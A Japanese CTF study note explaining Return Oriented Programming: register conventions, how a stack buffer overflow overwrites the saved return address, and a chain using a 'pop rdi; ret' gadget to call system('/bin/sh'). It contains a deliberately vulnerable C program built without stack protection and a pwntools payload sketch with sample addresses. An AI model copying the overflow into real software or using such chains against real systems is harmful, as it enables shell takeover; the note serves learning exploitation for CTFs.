---
title: "思考整理しながらROPをかみ砕いていく"
description: "ROP(Return Oriented Program)完全に理解したい"
date: 2026-12-19
tags: ["ctf","pwn","ROP"]
category: "note"
---
ただでさえpwnableって難しいのに更にROPって難しいですよね。これを書いているころにはCTF歴4年目ですが未だに何も分かりません(ガチ)

ここではROPの仕組みと基本的な考え方を殴り書きしていきます。

## アセンブリ系の前提知識
pwnでもアセンブリが重要になってくるのでざっくりまとめておきます。

- 構文

    `<命令(nem)> <dst> <src>`

- 命令(抜粋)

    - `mov` -> 値の代入
    - `lea` -> 実行アドレスの代入
    - `push` -> スタックに積む
    - `pop` -> スタックから取り出す
    - `ret` -> 呼び出し元に戻る
    - `syscall` -> システムコールを実行

- 関数実行

    - 第一引数から順に`rdi`,`rsi`,`rdx`,`rcx`,`r8`, `r9`に設定
    - `syscall`であれば`rax`にコール番号を設定
    - 戻り値は`rax`に

- 関数プロローグ
```asm
push rbp          ; 呼び出し元のベースポインタを退避
mov  rbp, rsp     ; この関数用のベースポインタを確定
```

- 関数エピローグ
```asm
mov  rsp, rbp     ; 確保したローカル変数領域を破棄（leave 相当）
pop  rbp          ; 呼び出し元のベースポインタを復元
ret               ; スタックトップの戻りアドレスへジャンプ
```

## ROPが刺さる仕組み
通常は関数が終了するときCPUはスタックから保存された**リターンアドレス**(RIP)を読み出して、そのアドレスが差す場所に戻ります。
ですが、この戻るアドレスを書き換えるとどうなるでしょうか？
```
[stack]

...
0x7fffffffdff8       0x0000000000401132   ← saved RIP (8byte)
0x7fffffffdff0       0x00007fffffffe010   ← saved RBP (8byte)  ← RBP


0x7fffffffdfef       ← buf[31] (bufの末尾)
...
0x7fffffffdfd0       ← buf[0]  ← RSP
...


```
上記のスタックを例にするとバッファオーバーフローで`buf[31]`よりさらに先、saved RIPの場所である0x7fffffffdff8アドレスの指す場所を書き換えれば実行後に戻る場所が変わり、やりたい放題できるという訳です。

そしてアドレスを書き換えた後`...; ret`で終わる**ガジェット**を組み合わせることでやりたい放題できるROPが実現できるわけです。<br>
また、ガジェットの組み合わせをROPチェーンと言います。

## ROPチェーンのイメージ

例えば以下のプログラムでROPを使って`system("/bin/sh")`を呼び出すことを考えてみましょう。
```c
/*
* pwn-me.c
* ビルドコマンド↓
* gcc -o pwn-me pwn-me.c -fno-stack-protector -no-pie -O0 -g
*/

#include <stdio.h>
#include <unistd.h>

void vuln() {
    char buf[32];
    read(0, buf, 0x100);   // 長さチェックなしでオーバーフロー可
}

int main() {
    vuln();
    return 0;
}
```
この場合、`buf`(32) + saved RBP(8) = 40バイトを適当な値で埋める必要があります。<br>
加えて第一引数である`rdi`に`"/bin/sh"`を代入し、その後`system`を呼び出せばOKなので、これを満たす良い感じのガジェットを組んでいきます。

**`ret`がスタックから次のアドレスを読み、そのアドレスへ飛ぶ**ことがROPの本質です。<br>
スタックから8バイト取り出して`rdi`に書き込み`ret`で次の命令に行く...と繰り返すと次のようなチェーンを構築できます。
```
[保存されたRIP] = pop rdi; ret
[次の値]       = "/bin/sh" のアドレス
[次の戻り先]   = system
[更に次の戻り先]   = exit など
```
これを元にpwntoolでエクスプロイトを構築すると以下のようになるでしょう。
```python
from pwn import *

pop_rdi = 0x401234
binsh   = 0x7ffff7f6d115
system  = 0x7ffff7e2a1e0

payload  = b"A" * (32+8)              # buf(32) + saved RBP(8) を埋める
payload += p64(pop_rdi)           # saved RIP を上書き
payload += p64(binsh)             # pop rdi が取り出す値
payload += p64(system)            # ret の飛び先
```
※関数の実行開始時点（call直後）に`rsp % 16 == 8`である必要があるため、チェーンが8バイトずれていた場合呼び出し前に`ret`を挟む必要があります

## まとめ
- ROPでは`...; ret`を組み合わせる
- `ret`で次の命令に飛ぶ
- `pop rdi;ret`→`<値>`とすると`rdi=<値>`となる

(気が向いたらret2libc,ORWも追記します)
